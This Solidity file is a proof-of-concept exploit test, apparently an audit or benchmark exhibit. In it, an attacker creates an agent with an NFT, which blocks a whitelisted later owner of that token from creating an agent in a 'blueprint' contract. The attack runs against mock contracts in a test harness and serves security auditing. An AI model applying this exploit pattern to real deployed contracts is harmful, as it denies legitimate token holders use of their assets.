// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_434_L02_r1 is ExhibitHarness {
    MockERC721 nft;
    address constant BOB1 = address(0xB0B1);
    address constant BOB2 = address(0xB0B2);
    address constant ALICE = address(0xA11CE);
    bytes4 constant CREATE_AGENT_WHITELIST_SELECTOR =
        bytes4(keccak256("createAgentWithWhitelistUsers(bytes32,string,address,string,uint256)"));

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(BOB2);
        _attacker(ALICE);
        _protocol(address(blueprint));

        _setup();

        // Probe before: Bob1 (whitelisted) creates agent with fresh NFT 456
        bytes memory dataBefore = abi.encodeWithSelector(
            CREATE_AGENT_WHITELIST_SELECTOR,
            bytes32(uint256(1)), "proposal1", address(0), "url1", 456
        );
        vm.prank(BOB1);
        (bool okBefore, ) = _probe("whitelistAgentCreation", address(blueprint), dataBefore);
        assertTrue(okBefore, "before probe failed");

        // Attacker Alice uses NFT 123, setting nftTokenIdMap[123] = Pickup
        vm.prank(ALICE);
        blueprint.createAgentWithNFT(bytes32(uint256(2)), "proposal2", address(0), "url2", 123);

        // Transfer NFT 123 to Bob2 (mock mint overwrites owner)
        nft.mint(BOB2, 123);

        // Probe after: Bob2 (whitelisted, new owner) tries to use token 123
        bytes memory dataAfter = abi.encodeWithSelector(
            CREATE_AGENT_WHITELIST_SELECTOR,
            bytes32(uint256(3)), "proposal3", address(0), "url3", 123
        );
        vm.prank(BOB2);
        (bool okAfter, ) = _probe("whitelistAgentCreation", address(blueprint), dataAfter);
        assertFalse(okAfter, "after probe should fail");
    }

    function _setup() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(BOB1);
        blueprint.addWhitelistAddress(BOB2);
        nft.mint(BOB1, 456);
        nft.mint(ALICE, 123);
    }
}
